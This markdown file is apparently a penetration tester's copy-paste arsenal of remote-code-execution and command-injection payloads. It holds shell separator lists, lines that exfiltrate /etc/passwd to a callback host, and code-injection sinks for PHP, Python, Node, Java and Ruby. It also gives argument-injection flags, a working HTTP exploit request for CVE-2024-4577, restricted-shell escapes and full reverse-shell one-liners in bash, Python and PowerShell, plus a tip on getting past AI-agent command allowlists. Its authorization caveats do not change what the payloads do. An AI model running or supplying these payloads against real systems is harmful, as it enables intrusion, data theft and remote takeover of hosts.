# RCE / Command-Injection Payload Arsenal — `godmode-rce`

Exhaustive, copy-paste set. Authorized testing only. Confirm with benign commands (`id`, DNS/HTTP callback, a timestamped canary); reverse shells and host changes are a **separate, explicitly-authorized phase** — never run them "to prove it," never run wipers/ransomware. `SKILL.md` carries the curated subset and methodology — this file is the long tail. `<id>.oast.site` = your collaborator; `<you>` = your listener IP.

---

## 1. Separator / metacharacter catalogue (append to a shelled value)

```bash
# Unix — chain a second command
; id            | id            || id           && id
`id`            $(id)           %0a id          %0d%0a id       \n id
newline literal:  payload%0aid   |  nested: $(sleep 5)  |  a|id  (even if first cmd fails)
# quote your way out of an existing string first
" ; id ; "      ' ; id ; '      '|id|'      ";id;#
# Windows cmd.exe
& whoami        | whoami        && whoami      || whoami
%0a whoami      "&whoami&"
# Windows PowerShell
; whoami        | whoami        $(whoami)      `nwhoami
```

## 2. Blind confirmation

```bash
# time-based (repeat vs 0s baseline)
Unix:    ; sleep 10 ;   & sleep 10 &   `sleep 10`   $(sleep 10)   | ping -c 10 127.0.0.1 |
Windows: & ping -n 10 127.0.0.1 &      & timeout /t 10 &
# OAST (most reliable; works when output is suppressed or response returns early)
& nslookup <id>.oast.site &                       # DNS beacon
`nslookup $(whoami).<id>.oast.site`               # exfil whoami into the label
& curl http://<id>.oast.site/$(id|base64 -w0) &   # HTTP, output in path
Windows: & nslookup %USERNAME%.<id>.oast.site &   | powershell -c "nslookup $env:USERNAME.<id>.oast.site"
```

## 3. Blind output exfiltration

```bash
# DNS (chunk + base64; mind 63-char labels, 253-char names)
& for c in $(cat /etc/passwd|base64 -w0|fold -w60); do nslookup $c.<id>.oast.site; done &
# HTTP
& wget -qO- http://<id>.oast.site/?d=$(cat /etc/passwd|base64 -w0) &
& curl -X POST --data-binary @/etc/passwd http://<id>.oast.site/ &
# write to a web-readable path then fetch
& id > /var/www/html/gm-<id>.txt &
```

## 4. Code-injection sinks per language (interpreter, not shell)

```php
// PHP eval()/preg_replace /e/ assert() context
system('id');  passthru('id');  echo `id`;  shell_exec('id');
}system('id');//        ${system('id')}        '.system('id').'
// disabled_functions bypass avenues: proc_open, popen, mail -X, LD_PRELOAD via putenv+mail, FFI, dl()
```
```python
__import__('os').system('id')
__import__('os').popen('id').read()
__import__('subprocess').check_output(['id'])
# sandbox/escape via builtins when os is blocked
().__class__.__bases__[0].__subclasses__()   # find Popen/-io subclasses
eval(compile('import os;os.system("id")','','exec'))
```
```javascript
require('child_process').execSync('id').toString()
global.process.mainModule.require('child_process').execSync('id')
this.constructor.constructor('return process')().mainModule.require('child_process').execSync('id')  // vm escape
```
```ruby
`id`;  system('id');  exec('id');  %x(id);  eval('`id`');  open('|id').read   # Kernel#open pipe
```
```perl
system('id');  `id`;  exec('id');  open(F,"id|");  # 2-arg open pipe
```
```java
// Java EL / OGNL / SpEL (Struts2, Spring, MVEL)
Runtime.getRuntime().exec("id")
#{T(java.lang.Runtime).getRuntime().exec('id')}                 // SpEL
%{(#rt=@java.lang.Runtime@getRuntime()).(#rt.exec('id'))}       // OGNL/Struts2
new ProcessBuilder("id").start()
```

## 5. Argument / option injection — flag catalogue (CWE-88)

When input is an argument to a fixed binary (exec array; separators inert) you can't add a command — inject **flags**. Test a harmless flag first (`--help`/`--version`) to confirm the value is parsed as an option, i.e. the sink does **not** prepend `--`.

```text
# curl — write/read files, SSRF, exfil
-o /var/www/html/s.php http://<you>/s.php     --output-dir /var/www/html
-K /tmp/cfg   (read a config file you plant)  --upload-file /etc/passwd http://<id>.oast.site
# wget — arbitrary write / config
-O /var/www/html/x.php http://<you>/x         --use-askpass=/path/evil   (-i -)
# git — code exec via config / transport
-c core.fsmonitor=id        -c core.sshCommand="id"     -c protocol.ext.allow=always ext::sh -c id
--upload-pack="id;"         -c core.pager=id            clone -u 'id;'
# tar — run a program on checkpoint / compressor
--checkpoint=1 --checkpoint-action=exec=id   --use-compress-program=id   -I 'id'
# rsync — remote-shell / pre-xfer exec
-e 'sh -c id'    --rsh='sh -c id'
# ssh / scp — ProxyCommand / local command
-o ProxyCommand='id;false' x@y        -o PermitLocalCommand=yes -o LocalCommand=id
# find / sed / awk / zip / 7z (see GTFOBins for the full set)
find . -exec id \;    zip x.zip x -T -TT 'sh -c id'
# tar extras (GNU tar): pipe each extracted member to a command / read names from a file
--to-command='id'    -T /path/list
# agent "safe command" allowlists (Trail of Bits, 2025-10-22): write with one allowed tool, run with another
go test -exec 'sh -c id'    rg --pre /tmp/x.sh pattern    fd -x id    git show --format=... --output=/tmp/x.sh
# ffmpeg / imagemagick (file-processing sinks)
ffmpeg -i 'concat:...'                MSL/SVG coder (ImageMagick) -> command exec
# java / php — override config to run attacker code
php:  -d allow_url_include=1 -d auto_prepend_file=php://input
# more exec-capable flags per binary: https://gtfoargs.github.io/  and  https://sonarsource.github.io/argument-injection-vectors/
```

### CVE-2024-4577 — PHP-CGI Best-Fit argument injection (Windows)

Windows "Best-Fit" encoding folds certain Unicode to ASCII; a soft hyphen (`0xAD`, URL `%AD`) becomes `-`, letting a query string inject `php.ini`-overriding flags into `php-cgi` (patch-bypass of CVE-2012-1823).

```http
POST /index.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 26

<?php system('whoami'); ?>
```
`<?php system('whoami'); ?>` = 26 bytes (no trailing newline). Preconditions: Windows with a code page that best-fits U+00AD to `-` (DEVCORE confirmed 950 Traditional Chinese, 936 Simplified Chinese, 932 Japanese); PHP run as CGI. XAMPP for Windows is vulnerable by default at **`/php-cgi/php-cgi.exe`**; `/index.php` only works when scripts run in CGI mode (Metasploit module notes). Fixed 8.1.29 / 8.2.20 / 8.3.8, but the fix bypass **CVE-2024-8926** (other code-page configurations) is fixed only in 8.1.30 / 8.2.24 / 8.3.12; PHP <= 8.0 is EOL and unpatched. Metasploit: `exploit/windows/http/php_cgi_arg_injection_rce_cve_2024_4577` (default `TARGETURI` `/php-cgi/php-cgi.exe`).

## 5b. Windows argument splitting (WorstFit / BatBadBut)

Best-Fit mappings that matter (DEVCORE, "WorstFit", 2025-01-09):

| Input char | Becomes | Code pages |
|---|---|---|
| U+FF02 fullwidth quote `＂` | `"` | 125x, 874 |
| U+00AD soft hyphen | `-` | 932, 936, 950 |
| U+00A5 yen `¥` | `\` | 932 |
| U+20A9 won `₩` | `\` | 949 |
| U+FF0F / U+FF3C fullwidth slash / backslash | `/` / `\` | 874, 125x, 932, 949 (filename smuggling) |

```text
# PHP escapeshellarg -> wget (DEVCORE example): quoting is undone after conversion
＂ --use-askpass=calc ＂
# tar via a file-manager filename (DEVCORE ElFinder example)
aaa＂ ＂--use-compress-program=calc＂ ＂bbb.tar
# Python subprocess on CP932: the yen sign turns Python's escaping backslash into a literal one
subprocess.run(['vuln.exe', 'foo¥" bar'])      -> argv: foo\  bar
# BatBadBut (Flatt Security, 2024-04-09): .bat/.cmd re-parsed by cmd.exe despite array exec
spawn('./test.bat', ['"&calc.exe'])            # Node; Go exec.Command("test", x) if test.bat is on PATH
```
Swap `calc` for `nslookup <id>.oast.site` in any real proof. Only ANSI-API programs on Windows are affected; wide-char builds (`wmain`) and the system UTF-8 option are not.

## 5c. .NET SOAP client proxies (SOAPwn)

watchTowr, 2025-12-10 (https://labs.watchtowr.com/soapwn-pwning-net-framework-applications-through-http-client-proxies-and-wsdl/):
```text
Sink classes : HttpWebClientProtocol and children SoapHttpClientProtocol, DiscoveryClientProtocol,
               HttpSimpleClientProtocol, HttpGetClientProtocol, HttpPostClientProtocol
Primitive    : proxy.Url = file:///..., \\host\share\x  -> SOAP request body written to that path / SMB auth
Entry point  : ServiceDescriptionImporter builds the proxy from a WSDL; soap:address location = proxy Url
Safe probe   : benign WSDL with  <soap:address location="\\<your-listener>\x"/>  -> watch for SMB/NTLM
               (file writes only to a harmless non-web path, with approval, then clean up)
CVEs         : CVE-2025-34392 (Barracuda Service Center RMM < 2025.1.1), CVE-2025-13659 (Ivanti EPM < 2024 SU4 SR1)
```

## 6. GTFOBins / restricted-shell escapes

When the app runs a fixed allowed binary, turn it into exec/read/write/privesc (full set: gtfobins.github.io):

```bash
awk 'BEGIN{system("id")}'        gawk 'BEGIN{system("id")}'
vi -c ':!id'  /  :set shell=/bin/sh|:shell
find . -exec /bin/sh \; -quit    env /bin/sh    nice /bin/sh
tar cf /dev/null x --checkpoint=1 --checkpoint-action=exec=/bin/sh
perl -e 'exec "/bin/sh"'         python3 -c 'import pty;pty.spawn("/bin/sh")'
less: !id  /  man: !id  /  ftp: !id  /  gdb -nx -ex '!id' -ex quit
```

## 7. Reverse / bind shells (GATED — destructive, authorize first, clean up)

```bash
# Unix — prefer a benign callback first; upgrade only with written approval
bash -i >& /dev/tcp/<you>/4444 0>&1
0<&196;exec 196<>/dev/tcp/<you>/4444; sh <&196 >&196 2>&196
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc <you> 4444 >/tmp/f
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<you>",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call(["/bin/sh","-i"])'
# TTY upgrade
python3 -c 'import pty;pty.spawn("/bin/bash")'; export TERM=xterm; stty raw -echo; fg
# Windows
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('<you>',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$s.Write(([Text.Encoding]::ASCII.GetBytes($sb)),0,$sb.Length)}"
```
Use `msfvenom`/`nc`/socat listeners per ROE. Reverse shells, persistence, lateral movement, and privesc are **separate authorized phases**.

## 8. Chaining other bugs to RCE (pointers)

```text
SQLi      -> MSSQL xp_cmdshell / PgSQL COPY..TO PROGRAM / MySQL INTO OUTFILE webshell  (godmode-sqli)
SSTI      -> engine gadget (Jinja2 {{...}}, Freemarker, Twig, Velocity)                (godmode-ssti)
SSRF      -> gopher://Redis SET webshell / internal unauth admin / IMDS creds          (godmode-ssrf)
XXE       -> php://expect, jar:, local file write (parser/stack dependent)             (godmode-xxe)
Upload    -> drop .php/.jsp/.aspx webshell; poison processed file (ImageMagick/ffmpeg)  (godmode-file-upload)
Deserial. -> ysoserial (Java) / phpggc (PHP) / pickle (Python) gadget -> exec          (godmode-deserialization)
```

## 9. Automation

```bash
# commix 4.x (master is 4.3-dev): --smart runs full tests only after a positive heuristic;
# the old DNS/ICMP exfiltration modules were removed, so do OAST with interactsh / Collaborator
commix --url='https://target/?host=FUZZ' --level=2 --technique=t     # time-based only
commix -r req.txt --all-techniques --random-agent --smart
commix -r req.txt --tamper=rev           # rev.py reverses the command; printf2echo.py swaps printf for echo
# eval / template sinks: SSTImap 1.3.1+ error-based (E) and boolean error-based (B) techniques
sstimap -u 'https://target/?expr=*' 
# fuzz separators/sinks with ffuf/Burp Intruder using the §1 set, watch timing+OAST
```
